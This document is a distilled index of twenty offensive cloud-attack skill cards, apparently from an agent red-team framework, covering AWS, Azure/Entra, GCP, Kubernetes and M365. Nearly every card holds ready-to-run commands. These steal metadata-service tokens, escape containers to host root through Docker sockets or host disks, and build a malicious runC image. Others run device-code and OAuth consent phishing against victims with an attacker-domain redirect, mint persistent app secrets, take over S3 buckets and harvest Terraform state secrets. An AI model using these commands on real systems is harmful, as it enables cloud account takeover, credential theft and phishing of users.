# Decepticon 战术层 · cloud（20 张）

> 蒸馏自 BitterSecurity/Decepticon `skills/` 目录。每节保留触发条件、章节骨架与首条可执行命令。


## aws-iam-enum
**用途**: Enumerate AWS IAM policies, detect privilege escalation paths per Rhino Security Labs canonical 21 primitives.
**触发词**: aws iam enumeration privesc rhino security labs 21 primitives policy escalation
**章节**: 1. Identity check | 2. Attached policies | 3. Check each privesc primitive | 4. Graph promotion | 5. Common chains
```bash
aws sts get-caller-identity
aws iam get-account-summary
```
```bash
aws iam list-attached-user-policies --user-name ME --output json > /tmp/attached.json
aws iam list-user-policies          --user-name ME --output json > /tmp/inline.json
aws iam list-groups-for-user        --user-name ME --output json > /tmp/groups.json
```
<!-- src: standard/cloud/aws-iam-enum/SKILL.md · 2579B -->

## aws-iam-passrole-chain
**用途**: AWS IAM privilege escalation via `iam:PassRole` chains — Lambda/Glue/Sagemaker/EC2/ECS PassRole to a higher-priv role, AssumeRole chains across accounts, sts:GetCallerIdentity recon, account hijack via legacy root-mfa-bypass.
**触发词**: aws iam passrole assumerole privilege escalation lambda glue sagemaker ec2 ecs role chain account pivot sts getcalleridentity
**章节**: Enumerate | Phase 1: Identify your PassRole targets | Phase 2: PassRole → execute as higher-priv role | Lambda — most common path | Glue Dev Endpoint | EC2 Instance Profile | SageMaker Notebook | Phase 3: AssumeRole chains across accounts | Phase 4: Privilege escalation classes (Pacu — `iam__privesc_scan`) | OPSEC | References
```bash
aws sts get-caller-identity                                  # who are you?
aws iam list-attached-user-policies --user-name $(aws sts get-caller-identity --query Arn --output text | cut -d/ -f2)
aws iam list-user-policies --user-name <you>
aws iam get-account-summary
# Or for a role (e.g., EC2 instance):
aws sts get-caller-identity                                  # check Arn = role
ROLE=$(aws sts get-caller-identity --query Arn --output text | cut -d/ -f2)
aws iam list-attached-role-policies --role-name $ROLE
aws iam list-role-policies --role-name $ROLE
```
```bash
# What roles can your principal PassRole?
# Check policy for iam:PassRole — note the Resource:
aws iam get-policy-version --policy-arn arn:aws:iam::aws:policy/<your-policy> --version-id v1 \
  | jq '.PolicyVersion.Document.Statement[] | select(.Action[]?=="iam:PassRole" or .Action=="iam:PassRole")'
# List all roles (need iam:ListRoles)
aws iam list-roles --query 'Roles[].[RoleName,AssumeRolePolicyDocument]' --output text
```
<!-- src: standard/cloud/aws-iam-passrole-chain/SKILL.md · 5975B -->

## azure-managed-identity
**用途**: Azure Managed Identity abuse — IMDS at 169.254.169.254 from compromised VM / App Service / Function, token exchange for Graph/ARM/KeyVault, federated workload identity abuse, hybrid AAD Connect MSOL credential extraction.
**触发词**: azure managed identity msi imds 169.254 system-assigned user-assigned graph arm keyvault workload identity aad connect msol federated
**章节**: Steal the token | Linux VM / Container | Windows VM | App Service / Function (different endpoint, requires `IDENTITY_HEADER`) | Common token audiences (`resource` param) | Use the token | Pivot patterns | Workload Identity (federated, no client secret) | AAD Connect MSOL (hybrid environments) | OPSEC | References
```bash
TOKEN=$(curl -s -H Metadata:true \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" \
  | jq -r .access_token)
```
```powershell
$h = @{Metadata="true"}
$r = Invoke-RestMethod -Uri "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" -Headers $h
$TOKEN = $r.access_token
```
<!-- src: standard/cloud/azure-managed-identity/SKILL.md · 4836B -->

## cloud-hunter-specialist-methods
**用途**: Evidence-led cloud hunter technical methods and evidence interpretation for the relevant environment.
**触发词**: cloud_hunter investigation methodology technical evidence handoff
**章节**: Policy and resource interpretation | Kubernetes boundaries | Metadata requests and SSRF evidence
<!-- src: standard/cloud/specialist-methods/SKILL.md · 2203B -->

## container-cve
**用途**: High-impact container-runtime CVE catalog — runC Leaky Vessels (CVE-2024-21626/-23651/-23652/-23653), CVE-2022-0185 (FUSE/legacy-fs), CVE-2019-5736 (runC binary replace), CRI-O Dirty COW analogs, Kubernetes API server CVE-2019-11247 (custom-resource RBAC bypass). Fingerprint → match → exploit.
**触发词**: container cve runc cve-2024-21626 leaky vessels cve-2019-5736 cve-2022-0185 fuse symlink containerd cri-o k8s api server
**章节**: Fingerprint the stack | Catalog | CVE-2024-21626 — runC "Leaky Vessels" WORKDIR escape | CVE-2024-23651/-23652/-23653 — BuildKit cache mount / RUN --mount escapes | CVE-2022-0185 — Linux FS context heap overflow | CVE-2019-5736 — runC binary overwrite | CVE-2019-14271 — Docker cp library injection | CVE-2018-15664 — Docker cp TOCTOU symlink race | Kubernetes CVE-2019-11247 — CR vs CRD RBAC bypass | CRI-O CVE-2022-0811 — kernel sysctl injection | Workflow | OPSEC | References
```bash
# Inside the target container
cat /etc/os-release                  # base image
cat /proc/version                     # host kernel
docker version 2>/dev/null            # if you have client+socket
ctr version 2>/dev/null
runc --version 2>/dev/null
# From kubelet metadata, if accessible:
curl -k https://127.0.0.1:10250/runningpods | jq '.items[0].metadata'
```
```bash
# Build a malicious image
cat > Dockerfile <<'EOF'
FROM scratch
WORKDIR /proc/self/fd/8
COPY pwn /pwn
ENTRYPOINT ["/pwn"]
EOF
# Then run on target. Public PoC: github.com/snyk/leaky-vessels-static-detector
```
<!-- src: standard/cloud/container/container-cve/SKILL.md · 4668B -->

## container-overview
**用途**: Container / Kubernetes attack category — pod escape, RBAC abuse, runtime CVE exploitation, socket-mount escape. Routing skill: identify the surface (pod-internal RCE vs API-level vs build-pipeline), then load the matching sub-skill.
**触发词**: container kubernetes k8s docker podman containerd cri-o pod rbac runtime escape supply chain image registry helm
**章节**: Sub-skills | Quick routing | Tooling
```
Container target identified?
├── You have RCE in a pod / container         → k8s-pod-escape
├── You have a Kubernetes SA token            → k8s-rbac-abuse
├── Socket mounted (`docker.sock`, etc.)      → docker-socket-mount
├── Runtime version is old / vulnerable       → container-cve
└── Unknown / all of above                     → start with k8s-pod-escape's Phase 1
```
<!-- src: standard/cloud/container/SKILL.md · 2592B -->

## docker-socket-mount
**用途**: Docker / containerd socket mounted into a container → host RCE. Common in CI runners, GitOps controllers (ArgoCD, Flux), and 'Docker-in-Docker' setups. Single-command escape via `docker run --rm --privileged -v /:/host alpine chroot /host`.
**触发词**: docker.sock containerd.sock dind docker-in-docker mounted socket /var/run host escape ci runner argocd flux jenkins gitlab
**章节**: Detect | Exploit — Docker socket | Exploit — containerd socket | Exploit — CRI-O socket | Common attack contexts | Persistence | OPSEC | Detection (defender lens, useful for triage)
```bash
ls -la /var/run/docker.sock /run/docker.sock /var/run/containerd/containerd.sock /run/containerd/containerd.sock 2>&1 | grep -v 'No such'
mount | grep -E 'docker\.sock|containerd\.sock'
# CRI-O variant
ls -la /var/run/crio/crio.sock 2>&1
```
```bash
# Launch a privileged container that mounts the host root
docker run --rm -it --privileged -v /:/host alpine chroot /host /bin/sh
# Done — you're root on the host.
# If `docker` binary isn't in your container, install it or talk to the API directly:
apk add docker-cli 2>/dev/null || apt-get install -y docker.io 2>/dev/null
# Or use curl on the UNIX socket:
curl --unix-socket /var/run/docker.sock -X POST -H 'Content-Type: application/json' \
  -d '{"Image":"alpine","Cmd":["chroot","/host","/bin/sh","-c","id > /host/tmp/owned"],"HostConfig":{"Binds":["/:/host"],"Privileged":true}}' \
  http://localhost/containers/create
```
<!-- src: standard/cloud/container/docker-socket-mount/SKILL.md · 3904B -->

## entra-conditional-access-bypass
**用途**: Entra Conditional Access bypass — discover policy gaps, exploit legacy-auth protocols (IMAP/POP/SMTP-AUTH/EWS), spoof device/platform/UA/location conditions, abuse service-principals + app-based auth excluded from CA, and break-glass account misuse.
**触发词**: conditional access ca bypass legacy auth basic auth imap pop smtp ews activesync device compliance trusted location user agent break glass service principal app auth mfa bypass
**章节**: Phase 1: Enumerate the policy surface | Authenticated (Graph) | Authenticated (roadrecon) | Unauth signals | Phase 2: Legacy auth bypass (basic auth survival) | ROPC spray (no MFA prompt) | SMTP-AUTH (Exchange Online) | IMAP / POP | EWS / Autodiscover with NTLM-over-OAuth | Phase 3: Device / platform spoofing | Trusted-location bypass | Phase 4: Service-principal / app-based bypass | Phase 5: Break-glass account abuse | Chains
```bash
TOKEN=<GLOBAL_READER_OR_SECREADER>
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://graph.microsoft.com/beta/policies/conditionalAccessPolicies" \
  | jq '.value[] | {n:.displayName, st:.state, users:.conditions.users, apps:.conditions.applications, plat:.conditions.platforms, loc:.conditions.locations, ctrl:.grantControls}'
```
```bash
roadrecon plugin policies > capolicies.json
# Look for: state=enabledForReportingButNotEnforced (audit-only), excludeUsers (BG accounts), excludeApplications, includeApplications missing 'All cloud apps'
```
<!-- src: standard/cloud/entra-conditional-access-bypass/SKILL.md · 8019B -->

## entra-device-code-phishing
**用途**: Entra ID OAuth device-code phishing for token theft, illicit consent grant via malicious app registration with delegated Graph scopes, refresh-token replay, and primary-refresh-token (PRT) abuse concepts.
**触发词**: entra device code phishing oauth illicit consent malicious app registration delegated scopes refresh token replay prt primary refresh token tokentactics graphrunner
**章节**: Phase 1: Device-code flow | Request the device code | Pretext delivery | Poll for the token | Family-of-Client-IDs (FOCI) — single token, all Microsoft apps | Phase 2: Illicit consent grant (malicious app) | Register the attacker app | Craft the consent URL | Exchange code for tokens at your redirect | Phase 3: Token replay | Phase 4: Primary Refresh Token (PRT) concepts | Chains | Tools | Detection signatures
```bash
# Use a first-party client ID (impersonate a Microsoft app — no consent prompt).
# AzureCLI: 04b07795-8ddb-461a-bbee-02f9e1bf7b46
# Teams:    1fec8e78-bce4-4aaf-ab1b-5451cc387264
# Office:   d3590ed6-52b3-4102-aeff-aad2292ab01c
CLIENT=04b07795-8ddb-461a-bbee-02f9e1bf7b46
TENANT=<TENANT>     # or "common"
resp=$(curl -s -X POST "https://login.microsoftonline.com/${TENANT}/oauth2/v2.0/devicecode" \
  -d "client_id=${CLIENT}&scope=https://graph.microsoft.com/.default offline_access openid profile")
echo "$resp" | jq .
DEV_CODE=$(echo "$resp" | jq -r .device_code)
```
```bash
while :; do
  r=$(curl -s -X POST "https://login.microsoftonline.com/${TENANT}/oauth2/v2.0/token" \
    -d "grant_type=urn:ietf:params:oauth:grant-type:device_code&client_id=${CLIENT}&device_code=${DEV_CODE}")
  err=$(echo "$r" | jq -r .error)
  case "$err" in
    authorization_pending) sleep 5 ;;
    null) echo "$r" | jq . ; ACCESS=$(echo "$r" | jq -r .access_token); REFRESH=$(echo "$r" | jq -r .refresh_token); break ;;
    *) echo "ERR: $err" ; break ;;
  esac
done
```
<!-- src: standard/cloud/entra-device-code-phishing/SKILL.md · 7517B -->

## entra-enum
**用途**: Entra ID / M365 reconnaissance — unauthenticated tenant discovery via OpenID config, GetUserRealm, autodiscover; user enumeration via login response codes and OneDrive; federation/MFA/CA posture; authenticated enumeration with ROADtools (roadrecon), AADInternals, MSGraph.
**触发词**: entra azure ad aad m365 office365 tenant discovery user enumeration onedrive getuserrealm openid federation roadrecon roadtools aadinternals graph conditional access mfa posture recon
**章节**: Phase 0: Tenant discovery (unauth) | Phase 1: User enumeration (unauth) | o365creeper — login endpoint response codes | OneDrive enumeration (no auth, no rate-limit log) | Teams presence (authenticated, but very low-noise) | Phase 2: Federation + MFA posture | Phase 3: Authenticated enumeration | roadrecon (ROADtools) | AADInternals (PowerShell — fewer Graph audit events) | MSGraph direct | Chains | Tools | Detection signatures | Decision gate
```bash
TARGET=<TARGET>           # e.g. contoso.com
# 1. OpenID config — tenant ID + auth endpoints
curl -s "https://login.microsoftonline.com/${TARGET}/.well-known/openid-configuration" | jq '{tenant: .issuer, authz: .authorization_endpoint, token: .token_endpoint}'
# 2. GetUserRealm — federation type (Managed | Federated | Unknown)
curl -s "https://login.microsoftonline.com/getuserrealm.srf?login=any@${TARGET}&xml=1"
# 3. Autodiscover — federated IdP hint (ADFS, Okta, PingFed)
curl -s "https://autodiscover-s.outlook.com/autodiscover/autodiscover.svc" \
  -H "Content-Type: text/xml; charset=utf-8" \
  -H "SOAPAction: \"http://schemas.microsoft.com/exchange/2010/Autodiscover/Autodiscover/GetFederationInformation\"" \
  -d @- <<XML | xmllint --format -
```
```bash
TENANT=$(curl -s "https://login.microsoftonline.com/${TARGET}/.well-known/openid-configuration" | jq -r .issuer | awk -F/ '{print $4}')
echo "$TENANT"   # GUID
```
<!-- src: standard/cloud/entra-enum/SKILL.md · 7789B -->

## entra-privesc
**用途**: Entra ID privilege escalation + persistence — app role/owner abuse, service-principal credential addition, dynamic group membership abuse, Administrative Unit role assignment, hybrid identity attacks (Connect, PHS, PTA, Seamless SSO, Golden SAML), Graph API privesc paths.
**触发词**: entra azure ad privilege escalation persistence app owner service principal credential addition dynamic group administrative unit hybrid aad connect phs pta seamless sso golden saml graph api privesc
**章节**: Phase 0: Map current privileges | Phase 1: App role / app owner abuse | Owner → credential addition → app's directory roles | Adding a high-priv app role to your SP | Phase 2: Service principal credential addition (persistence) | Phase 3: Dynamic group abuse | Phase 4: Administrative Unit (AU) abuse | Phase 5: Hybrid identity attacks | AAD Connect → MSOL DCSync | Pass-Through Authentication (PTA) skeleton key | Password Hash Sync (PHS) abuse | Seamless SSO Silver Ticket → arbitrary cloud user | Golden SAML | Phase 6: Graph API privesc primitives
```bash
TOKEN=<MS_GRAPH_TOKEN>
# Roles I directly hold
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://graph.microsoft.com/v1.0/me/memberOf?\$select=displayName,roleTemplateId" | jq .
# Apps I OWN (owners can mint credentials)
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://graph.microsoft.com/v1.0/me/ownedObjects" | jq '.value[]|{type:.["@odata.type"],id,name:.displayName}'
# Groups where I'm an owner (can add members)
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://graph.microsoft.com/v1.0/me/ownedObjects?\$filter=isof('microsoft.graph.group')"
```
```bash
APP_OBJ=<APP_OBJECT_ID>     # not appId — objectId of the Application
# Mint a 2-year client secret on an app you OWN:
curl -s -X POST -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  "https://graph.microsoft.com/v1.0/applications/${APP_OBJ}/addPassword" \
  -d '{"passwordCredential":{"displayName":"backup-cred","endDateTime":"2027-01-01T00:00:00Z"}}'
# Returned secretText -> auth as the service principal:
curl -s -X POST "https://login.microsoftonline.com/<TENANT>/oauth2/v2.0/token" \
  -d "client_id=<APP_ID>&client_secret=<SECRET>&grant_type=client_credentials&scope=https://graph.microsoft.com/.default"
```
<!-- src: standard/cloud/entra-privesc/SKILL.md · 10938B -->

## gcp-org-escalation
**用途**: GCP organization-level privilege escalation — cross-project pivoting, org policy bypass, service account impersonation chains, Terraform state secrets, and GKE cluster compromise. Escalate from single-project access to org-wide control.
**触发词**: gcp google cloud organization escalation privilege cross-project pivot service account impersonation org policy bypass terraform state gke cluster iam enumeration gcloud resource manager bigquery cloud function
**章节**: Quick Reference | MITRE ATT&CK Mapping | 1. IAM Enumeration at Organization Level | 2. Cross-Project Service Account Impersonation | 3. Org Policy Constraint Bypass | 4. Terraform State Access | 5. GKE Cluster Pivoting | 6. Cross-Service Pivoting | 7. Persistence at Org Level | Tools & Resources | Detection Signatures | Error Handling & Edge Cases | Decision Gate
```bash
# Current identity and project
gcloud auth list
gcloud config get-value project
gcloud organizations list
# Enumerate org-level IAM
gcloud organizations get-iam-policy <ORG_ID> --format=json
# List all projects in org
gcloud projects list --filter="parent.id=<ORG_ID>" --format="table(projectId,name,lifecycleState)"
# Test cross-project service account impersonation
gcloud auth print-access-token --impersonate-service-account=<SA_EMAIL>
```
```bash
# List organization
ORG_ID=$(gcloud organizations list --format="value(ID)" | head -1)
echo "Org ID: $ORG_ID"
# Org-level IAM policy (who has org-wide access)
gcloud organizations get-iam-policy "$ORG_ID" --format=json > org_iam.json
cat org_iam.json | jq '.bindings[] | select(.role | test("admin|owner|editor|security")) | {role, members}'
# List all folders
gcloud resource-manager folders list --organization="$ORG_ID" --format="table(name,displayName)" > folders.txt
# Enumerate folder-level IAM
while read folder_id; do
```
<!-- src: standard/cloud/gcp-org-escalation/SKILL.md · 16471B -->

## gcp-svc-account-impersonation
**用途**: GCP service account impersonation chain — IAM `roles/iam.serviceAccountTokenCreator`, `roles/iam.serviceAccountUser`, `actAs` on Cloud Functions / Cloud Run / Compute Engine. Pivot from low-priv SA to org-admin via chained impersonation.
**触发词**: gcp google cloud service account impersonation token creator actAs roles/iam compute cloud functions cloud run workload identity
**章节**: Steal the token | From GCE / GKE / Cloud Run / Functions | From a leaked key.json | Phase 1: Enumerate current permissions | Phase 2: Impersonation primitives | `roles/iam.serviceAccountTokenCreator` | `iam.serviceAccountKeys.create` | `cloudfunctions.functions.update` + `actAs` | `compute.instances.setMetadata` | `compute.projects.setCommonInstanceMetadata` | Phase 3: Cross-project pivot | OPSEC | References
```bash
TOKEN=$(curl -s -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
  | jq -r .access_token)
# All service accounts on the VM:
curl -s -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/"
```
```bash
gcloud auth activate-service-account --key-file=key.json
TOKEN=$(gcloud auth print-access-token)
```
<!-- src: standard/cloud/gcp-svc-account-impersonation/SKILL.md · 5290B -->

## imds-pivot
**用途**: Pivot from SSRF or RCE to cloud Instance Metadata Service (IMDS) — extract IAM role creds, instance identity, user-data secrets.
**触发词**: imds metadata ssrf aws gcp azure instance metadata service pivot
**章节**: 1. Identify the cloud provider | 2. AWS — extract IAM role creds | 3. AWS — user-data (often holds secrets) | 4. GCP — service account tokens | 5. Azure — managed identity tokens | 6. SSRF through filters | 7. IMDSv2 bypass attempts (when v2 enforced) | 8. Promote | OPSEC | CVSS | Defender remediation | Known exemplars
```
metadata_endpoints("aws")  → returns full URL list for AWS
metadata_endpoints("gcp")
metadata_endpoints("azure")
```
```bash
ROLE=$(curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/")
curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE" > /tmp/creds.json
```
<!-- src: standard/cloud/imds-pivot/SKILL.md · 7007B -->

## k8s-pivot
**用途**: Kubernetes attack playbook — service-account token theft, RBAC abuse, pod escape, hostPath mount abuse, kube-api-server pivoting.
**触发词**: kubernetes k8s pod escape cluster compromise lateral
**章节**: 1. Identify the cluster you're in | 2. Inventory permissions | 3. RBAC escalation primitives | 4. Pod escape — host root via hostPath | 5. Secrets harvest | 6. Container runtime escapes (when you have privileged pod or specific caps) | 7. Pivoting from the API server | 8. Promote | OPSEC | CVSS | Defender remediation (high-level)
```bash
# Service account token (default mount)
cat /var/run/secrets/kubernetes.io/serviceaccount/token > /tmp/sa.tok
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt > /tmp/ca.crt
# API server address
echo $KUBERNETES_SERVICE_HOST $KUBERNETES_SERVICE_PORT_HTTPS
# Or: env | grep KUBE
```
```bash
KUBECTL="kubectl --token=$(cat /tmp/sa.tok) --certificate-authority=/tmp/ca.crt \
         --server=https://$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT_HTTPS"
# What can I do in my own namespace?
$KUBECTL auth can-i --list --namespace=$(cat .../namespace) > /tmp/can_ns.txt
# Cluster-wide?
$KUBECTL auth can-i --list > /tmp/can_cluster.txt
# Specifically check the high-value verbs
for verb in get list create delete patch update; do
  for res in secrets pods deployments daemonsets nodes clusterroles rolebindings serviceaccounts; do
    $KUBECTL auth can-i $verb $res --all-namespaces 2>/dev/null | \
```
<!-- src: standard/cloud/k8s-pivot/SKILL.md · 6205B -->

## k8s-pod-escape
**用途**: Kubernetes pod escape to node — privileged container abuse, hostPath mount escape, hostPID/hostIPC, capability misuse (SYS_ADMIN, SYS_PTRACE), runC CVE chains. Pivots from RCE-in-pod to full node compromise.
**触发词**: kubernetes k8s pod escape container break out hostpath privileged hostpid hostipc capabilities cgroups runc cve-2022-0185 cve-2024-21626 leaky vessels
**章节**: Phase 1: Enumerate the container | Phase 2: Detect escape primitives (check each, escalate via the first that works) | 2.1 Privileged container | 2.2 hostPath mount to / or /etc or /var/run/docker.sock | 2.3 hostPID + SYS_PTRACE (no privileged needed) | 2.4 CAP_SYS_ADMIN without --privileged | 2.5 runC CVE chain (CVE-2024-21626 "Leaky Vessels") | 2.6 Service-account token → API server abuse | Phase 3: Post-escape on node | OPSEC | References
```bash
# Identify how you're contained
cat /proc/self/status | grep -E '^(Cap|Seccomp|NoNewPriv)'
cat /proc/1/status | grep -i cap
mount | grep -E 'cgroup|hostpath|/var/run/docker.sock|/var/run/crio'
ls -la /dev | head -20
id
hostname
# Service-account token
cat /var/run/secrets/kubernetes.io/serviceaccount/token | head -c 60
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
```
```bash
# Privileged = full host kernel access. CapEff: 0000003fffffffff is the giveaway.
grep CapEff /proc/self/status
# 0000003fffffffff or "ALL" → you're privileged. /dev/sda1, /dev/kmsg etc are visible.
ls -la /dev/sda* /dev/nvme*
# Mount host filesystem:
mkdir /mnt/host
mount /dev/sda1 /mnt/host          # adjust device — `lsblk` to confirm
chroot /mnt/host /bin/bash
# Now you're root on the node.
```
<!-- src: standard/cloud/container/k8s-pod-escape/SKILL.md · 6362B -->

## k8s-rbac-abuse
**用途**: Kubernetes RBAC privilege escalation paths — ClusterRole/Role enumeration via `kubectl auth can-i --list`, abuse of pods/exec, pods/portforward, secrets get, escalate verb, bind verb, impersonate verb, system:masters group abuse, ServiceAccount token theft and reuse.
**触发词**: kubernetes k8s rbac role privilege escalation can-i pods/exec secrets list escalate bind impersonate serviceaccount cluster-admin system:masters
**章节**: Phase 1: Enumerate current permissions | Phase 2: Classic escalation paths | 2.1 `pods/exec` or `pods/attach` on a privileged pod | 2.2 `secrets get/list` cluster-wide | 2.3 `create pods` — run a privileged pod yourself | 2.4 `escalate` verb | 2.5 `bind` verb | 2.6 `impersonate` verb | 2.7 `nodes/proxy` — bypass RBAC via kubelet | Phase 3: Token persistence | OPSEC | References
```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
APISERVER=https://kubernetes.default.svc
# Set up kubectl with the stolen token
kubectl config set-credentials hacked --token="$TOKEN"
kubectl config set-cluster c --server=$APISERVER --insecure-skip-tls-verify
kubectl config set-context c --cluster=c --user=hacked --namespace=$NS
kubectl config use-context c
# Enumerate everything you can do
kubectl auth can-i --list                    # in your namespace
```
```bash
# Find pods you can exec into
kubectl auth can-i create pods/exec
# Find privileged pods
kubectl get pods -A -o json | jq '.items[] | select(.spec.containers[]?.securityContext?.privileged == true) | "\(.metadata.namespace)/\(.metadata.name)"'
# Exec → escape (see k8s-pod-escape skill)
kubectl exec -it -n kube-system privileged-pod-name -- /bin/sh
```
<!-- src: standard/cloud/container/k8s-rbac-abuse/SKILL.md · 6599B -->

## m365-mailbox-compromise
**用途**: Microsoft 365 mailbox compromise chain — OAuth consent phishing, delegate access abuse, mail rule persistence, and token theft via device code phishing. Full kill chain from initial access to persistent email collection.
**触发词**: m365 microsoft 365 office 365 mailbox compromise oauth consent phishing device code phishing delegate access mail rule forwarding application impersonation exchange online token theft email collection outlook graph api
**章节**: Quick Reference | MITRE ATT&CK Mapping | 1. OAuth Consent Grant Phishing | Craft Malicious OAuth Application | Evasion: Disguise the Application | 2. Device Code Phishing | 3. ApplicationImpersonation & Delegate Access | 4. Mail Rule Persistence | Inbox Rules via Graph API | Transport/Mail Flow Rules (Admin-Level) | 5. Email Collection & Exfiltration | 6. Token Refresh & Long-Term Persistence | Tools & Resources | Detection Signatures
```bash
# Device code phishing — initiate auth flow
curl -s "https://login.microsoftonline.com/common/oauth2/v2.0/devicecode" \
  -d "client_id=d3590ed6-52b3-4102-aeff-aad2292ab01c&scope=offline_access Mail.Read Mail.ReadWrite"
# Poll for token after victim enters code
curl -s "https://login.microsoftonline.com/common/oauth2/v2.0/token" \
  -d "grant_type=urn:ietf:params:oauth:grant-type:device_code&client_id=d3590ed6-52b3-4102-aeff-aad2292ab01c&device_code=<DEVICE_CODE>"
# List mailbox messages via Graph API
curl -s "https://graph.microsoft.com/v1.0/me/messages?\$top=50&\$select=subject,from,receivedDateTime" \
  -H "Authorization: Bearer <ACCESS_TOKEN>" | jq '.value[] | {subject,from,receivedDateTime}'
# Create inbox forwarding rule
```
```bash
# Register app in attacker-controlled Azure AD tenant
# Azure Portal → App Registrations → New Registration
# Redirect URI: https://<ATTACKER_DOMAIN>/callback
# Request permissions: Mail.Read, Mail.ReadWrite, Contacts.Read, Files.Read
# Build consent URL — victim clicking grants access
CONSENT_URL="https://login.microsoftonline.com/common/adminconsent?client_id=<MALICIOUS_APP_ID>&redirect_uri=https://<ATTACKER_DOMAIN>/callback&scope=https://graph.microsoft.com/.default"
# For user-level consent (no admin required):
USER_CONSENT="https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=<MALICIOUS_APP_ID>&response_type=code&redirect_uri=https://<ATTACKER_DOMAIN>/callback&scope=Mail.Read+Mail.ReadWrite+offline_access&response_mode=query"
# After victim consents, exchange auth code for tokens
curl -s -X POST "https://login.microsoftonline.com/common/oauth2/v2.0/token" \
```
<!-- src: standard/cloud/m365-mailbox-compromise/SKILL.md · 14633B -->

## s3-takeover
**用途**: Detect and claim dangling S3 buckets referenced by subdomains (CNAME → s3 hostnames where bucket no longer exists).
**触发词**: s3 bucket takeover dangling cname
**章节**: 1. Enumerate subdomains pointing at S3 | 2. Verify dangling | 3. Claim the bucket | 4. Demonstrate impact (safe) | 5. Impact framing | 6. Promote | CVSS | Defender remediation | Known exemplars
```bash
# Subdomain dump
subfinder -d example.com -silent > /tmp/subs.txt
# Check CNAMEs
for s in $(cat /tmp/subs.txt); do
  cname=$(dig +short CNAME "$s" 2>/dev/null | head -1)
  if echo "$cname" | grep -qE 's3.*amazonaws|cloudfront'; then
    echo "$s -> $cname"
  fi
done > /tmp/s3-candidates.txt
```
```bash
# Try to GET the subdomain - look for the S3 "NoSuchBucket" error
curl -s -o /tmp/r.html "https://$SUBDOMAIN/" -w '%{http_code}\n'
grep -E 'NoSuchBucket|BucketNotFound|<Code>NoSuchBucket</Code>' /tmp/r.html
# Or query the bucket name directly
BUCKET=$(echo "$CNAME" | awk -F'.' '{print $1}')
aws s3 ls "s3://$BUCKET/" --no-sign-request 2>&1
# "NoSuchBucket" / "The specified bucket does not exist" = dangling
```
<!-- src: standard/cloud/s3-takeover/SKILL.md · 5059B -->

## terraform-state-leak
**用途**: Exploit exposed Terraform state files — secrets, cloud creds, RDS passwords, IAM keys, and infrastructure topology in plain JSON.
**触发词**: terraform state leak secrets tfstate
**章节**: 1. Discover exposed state files | 2. Parse the state | 3. Topology gold-mine | 4. Validate IAM keys | 5. RDS pivot | 6. Promote | OPSEC | CVSS | Defender remediation | Known exemplars
```bash
# Common paths
for path in '/terraform.tfstate' '/terraform.tfstate.backup' \
            '/.terraform/terraform.tfstate' '/infra/terraform.tfstate' \
            '/deploy/terraform.tfstate' '/scripts/terraform.tfstate'; do
  curl -sf "https://$TARGET$path" -o "/tmp/tf-$(basename $path)" && \
    echo "FOUND: $TARGET$path"
done
# Or scan with feroxbuster
feroxbuster -u "https://$TARGET" -w /tmp/tf-paths.txt \
  -x tfstate,tfstate.backup,tfstate.json
```
```bash
# Public bucket scan
aws s3 ls "s3://$BUCKET/" --no-sign-request --recursive | grep -E '\.tfstate'
# Common bucket-name patterns to enumerate
for prefix in "$ORG-terraform" "$ORG-tfstate" "$ORG-infra-state" \
              "tf-state-$ORG" "$ORG-iac" "terraform-$ORG"; do
  aws s3 ls "s3://$prefix" --no-sign-request 2>&1 | head -3
done
```
<!-- src: standard/cloud/terraform-state-leak/SKILL.md · 6716B -->